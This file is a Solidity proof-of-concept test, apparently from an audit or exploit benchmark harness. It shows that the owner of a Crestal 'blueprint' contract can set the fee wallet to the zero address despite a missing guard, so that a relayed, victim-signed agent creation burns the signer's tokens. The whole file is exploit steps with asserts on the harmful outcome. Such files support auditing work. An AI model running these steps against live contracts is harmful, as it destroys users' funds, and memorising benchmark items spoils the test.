// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9012_L01_r1 is ExhibitHarness {
    function _setupPayments(address signer) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayments(signer);

        // Owner zeroes fee wallet -- should be blocked by zero-address guard.
        vm.prank(address(this));
        blueprint.setFeeCollectionWalletAddress(address(0));

        // Relayer submits signed agent creation.
        bytes32 pid = keccak256("proj-zero-fee");
        string memory prop = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(mockToken), sig);

        // Harmful outcome: fee wallet zeroed and signer's tokens lost.
        assertEq(blueprint.feeCollectionWalletAddress(), address(0), "fee wallet not zeroed");
        assertEq(mockToken.balanceOf(signer), 900e18, "signer funds not taken");
    }
}
